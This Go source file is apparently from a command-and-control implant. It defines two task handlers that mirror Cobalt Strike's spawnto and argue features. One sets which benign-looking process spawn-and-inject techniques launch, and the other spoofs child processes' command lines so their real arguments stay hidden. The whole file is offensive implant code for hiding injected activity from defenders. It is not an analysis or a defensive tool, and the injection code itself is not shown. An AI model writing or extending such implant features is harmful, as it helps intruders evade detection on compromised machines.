//go:build linux || windows || darwin
// +build linux windows darwin

package main

import "strings"

// `set_spawnto` and `set_argue` mirror Cobalt Strike's spawnto/argue: they change
// the session defaults that spawn-and-inject techniques read, not a per-task
// argument. Per-task targets still win over the session default.
func handleSetSpawnTo(task Task, res *TaskResult) {
	image := strings.TrimSpace(task.Command)
	if image == "" {
		spawnMu.RLock()
		cur := spawnToImage
		spawnMu.RUnlock()
		if cur == "" {
			res.Output = "spawnto: unset (spawn falls back to a random benign host)"
		} else {
			res.Output = "spawnto: " + cur
		}
		return
	}
	if strings.EqualFold(image, "clear") || strings.EqualFold(image, "reset") || image == "-" {
		setSpawnTo("")
		res.Output = "spawnto cleared (random benign host per call)"
		return
	}
	setSpawnTo(image)
	res.Output = "spawnto set to " + image
}

func handleSetArgue(task Task, res *TaskResult) {
	line := strings.TrimSpace(task.Command)
	if line == "" {
		cur := currentArgue()
		if cur == "" {
			res.Output = "argue: unset (children expose their real command line)"
		} else {
			res.Output = "argue: " + cur
		}
		return
	}
	if strings.EqualFold(line, "clear") || strings.EqualFold(line, "reset") || line == "-" {
		setArgue("")
		res.Output = "argue cleared"
		return
	}
	setArgue(line)
	res.Output = "argue set to: " + line
}
